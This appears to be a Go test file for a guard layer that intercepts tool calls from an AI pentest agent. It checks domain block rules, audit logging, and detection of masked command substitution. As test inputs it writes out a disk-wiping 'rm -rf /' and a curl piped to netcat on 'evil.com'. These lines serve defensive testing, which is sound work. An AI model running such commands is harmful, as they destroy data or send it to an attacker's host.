package guard

import (
	"context"
	"encoding/json"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/intercept"
	"github.com/Autumn-27/artex/targetgate"
	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

// TestSystemBlockMessagePreservedIsBrainInput pins the platform-governance framing
// (systemBlockMessage) to its original Chinese bytes. That framing is the model-facing
// tool_result that steers the pentest agent away from bypassing an intercept block
// (see guard.go doc comment + the F14 보존 판단). For the ask-block paths the same
// framed string also lands in the /api/audit record via g.record, so one string serves
// both the agent input and the audit display — it must NOT be translated, or benchmarked
// agent behavior could drift. This test fails if the framing is accidentally localized.
func TestSystemBlockMessagePreservedIsBrainInput(t *testing.T) {
	got := systemBlockMessage("<原因>")
	want := "【ARTEX 平台管控·非目标防御】此调用被平台拦截。原因：<原因>。此操作被禁止。"
	if got != want {
		t.Errorf("systemBlockMessage framing drifted (F14 두뇌 보존 — 원문 유지해야 함):\n got %q\nwant %q", got, want)
	}
}

var _ = hook.PreToolUse

type blockRules []db.AssetInterceptRule

func (r blockRules) ListAssetInterceptRules() ([]db.AssetInterceptRule, error) { return r, nil }
func (r blockRules) TaskInterceptRulesSplit(taskID int64) (block, allow []db.AssetInterceptRule, err error) {
	if taskID == 7 {
		block = []db.AssetInterceptRule{{Kind: "exact_domain", Pattern: "task.example", Enabled: true}}
	}
	return block, nil, nil
}

// A call to a blocked asset is denied by the hooks of a worker and by those of the
// planner and main agent.
func TestBlockedTargetsAreDeniedForEveryAgent(t *testing.T) {
	store := openTestDB(t)
	ic := intercept.New(store)
	ic.SetTargets(targetgate.New(blockRules{{Kind: "exact_domain", Pattern: "blocked.example", Enabled: true}}, nil))
	g := NewWithInterceptor(ic)
	g.SetTaskID(7)

	conv := time.Now().UnixNano()
	call := func(reg *hook.Registry, command string) (bool, string) {
		input, _ := json.Marshal(map[string]string{"command": command, "marker": strconv.FormatInt(conv, 10)})
		blocked, reason, _ := reg.PreToolUse(context.Background(), "Bash", input)
		return blocked, reason
	}
	for name, reg := range map[string]*hook.Registry{"worker": g.Hooks(), "planner": g.RuleHooks()} {
		for _, host := range []string{"blocked.example", "task.example"} {
			blocked, reason := call(reg, "curl https://"+host+"/")
			if !blocked || !strings.Contains(reason, "平台管控") || !strings.Contains(reason, "대상: https://"+host) {
				t.Errorf("%s, %s: blocked=%v %q", name, host, blocked, reason)
			}
		}
	}
	for name, reg := range map[string]*hook.Registry{"worker": g.Hooks(), "planner": g.RuleHooks()} {
		if blocked, _ := call(reg, "rm -rf /tmp/x; curl https://open.example/"); !blocked {
			t.Errorf("%s: the intercept rules must apply", name)
		}
		if blocked, reason := call(reg, "curl https://open.example/"); blocked {
			t.Errorf("%s: an ordinary command must run: %q", name, reason)
		}
	}

	// The denials show up in the approval history as made by a rule.
	var rows int
	if err := store.QueryRow(`SELECT count(*) FROM intercept_pending WHERE tool_input->>'marker'=$1
		AND status='denied' AND decision_source='rule' AND audit->>'rule_name' LIKE '%.example'`,
		strconv.FormatInt(conv, 10)).Scan(&rows); err != nil || rows != 4 {
		t.Errorf("history has %d denials by rule, want 4 (%v)", rows, err)
	}
	if _, err := store.Exec(`DELETE FROM intercept_pending WHERE tool_input->>'marker'=$1`, strconv.FormatInt(conv, 10)); err != nil {
		t.Error(err)
	}
}

// A tool whose schema is withheld is called through ExecuteExtraTool. What it reaches is
// checked all the same, and the history names the tool itself.
func TestBlockedTargetsOfDeferredTools(t *testing.T) {
	store := openTestDB(t)
	ic := intercept.New(store)
	ic.SetTargets(targetgate.New(blockRules{{Kind: "exact_domain", Pattern: "blocked.example", Enabled: true}}, nil))
	g := NewWithInterceptor(ic)
	g.SetTaskID(7)
	marker := strconv.FormatInt(time.Now().UnixNano(), 10)
	t.Cleanup(func() { _, _ = store.Exec(`DELETE FROM intercept_pending WHERE tool_input->>'marker'=$1`, marker) })
	for name, reg := range map[string]*hook.Registry{"worker": g.Hooks(), "planner": g.RuleHooks()} {
		for _, c := range []struct {
			host string
			want bool
		}{{"blocked.example", true}, {"task.example", true}, {"open.example", false}} {
			input, _ := json.Marshal(map[string]any{"tool_name": "mcp__browser__navigate",
				"params": map[string]string{"url": "https://" + c.host + "/", "marker": marker}})
			blocked, reason, _ := reg.PreToolUse(context.Background(), "ExecuteExtraTool", input)
			if blocked != c.want {
				t.Errorf("%s, %s: blocked=%v %q", name, c.host, blocked, reason)
			}
		}
	}
	var rows int
	if err := store.QueryRow(`SELECT count(*) FROM intercept_pending WHERE tool_input->>'marker'=$1
		AND tool_name='mcp__browser__navigate' AND status='denied'`, marker).Scan(&rows); err != nil || rows != 4 {
		t.Errorf("history has %d denials of the tool, want 4 (%v)", rows, err)
	}
	// Nothing to look into: the tool itself answers what is wrong with the call.
	for _, input := range []string{`{}`, `{"tool_name":7}`, `[]`, `{"tool_name":"ExecuteExtraTool","params":{"tool_name":"ExecuteExtraTool"}}`} {
		if blocked, reason, _ := g.Hooks().PreToolUse(context.Background(), "ExecuteExtraTool", []byte(input)); blocked {
			t.Errorf("%s: %q", input, reason)
		}
	}
}

// The tool list of a diagnostic task is for its workers. The main agent steers such a
// task with tools of its own.
func TestDiagnosticToolListIsForWorkers(t *testing.T) {
	g := New()
	g.diagnostic = &diagnosticScope{}
	if blocked, _, _ := g.Hooks().PreToolUse(context.Background(), "set_goals", []byte(`{}`)); !blocked {
		t.Error("a worker must be held to the tool list")
	}
	if blocked, reason, _ := g.RuleHooks().PreToolUse(context.Background(), "set_goals", []byte(`{}`)); blocked {
		t.Errorf("the main agent must keep its tools: %s", reason)
	}
}

func openTestDB(t *testing.T) *db.DB {
	t.Helper()
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skipf("no database config (%v)", err)
	}
	store, err := db.Open(dsn)
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	t.Cleanup(func() { store.Close() })
	return store
}

// TestMaskedSubstitutionIsCaught verifies a masked command substitution (VAR=***
// followed by more command text — a model self-censoring $(…) ) is blocked before
// execution with the corrective message, while legitimate commands pass through.
func TestMaskedSubstitutionIsCaught(t *testing.T) {
	g := New()
	run := func(tool, cmd string) (bool, string) {
		field := "command"
		if tool == "shell_send" {
			field = "text"
		}
		input, _ := json.Marshal(map[string]string{field: cmd})
		b, msg, _ := g.Hooks().PreToolUse(context.Background(), tool, input)
		return b, msg
	}
	// The three real shapes from the task run, across the shell tools.
	for _, tc := range []struct {
		tool, cmd string
	}{
		{"Bash", `TOKEN=*** -o login_resp.txt | python3 -c "print(1)"`},
		{"Bash", "cd /app && TOKEN=*** -s -X POST \"$B/login\""},
		{"shell_open", `TOK=*** -c 'print(open("t.txt").read())'`},
		{"shell_send", `PASSWORD=*** && echo "$PASSWORD"`},
	} {
		blocked, msg := run(tc.tool, tc.cmd)
		if !blocked {
			t.Errorf("masked substitution not caught: %q", tc.cmd)
		}
		if !strings.Contains(msg, "가리지 말고") {
			t.Errorf("expected corrective message for %q, got %q", tc.cmd, msg)
		}
	}
	// Legitimate commands — including a real substitution and an unrelated *** — pass.
	for _, cmd := range []string{
		`TOKEN=$(curl -s "$B/login") && echo "$TOKEN"`,
		`echo "rating: ***" > note.txt`,
		`grep -R "***" .`,
		`chmod *** file 2>/dev/null; ls`,
	} {
		if blocked, _ := run("Bash", cmd); blocked {
			t.Errorf("legitimate command wrongly blocked: %q", cmd)
		}
	}
}
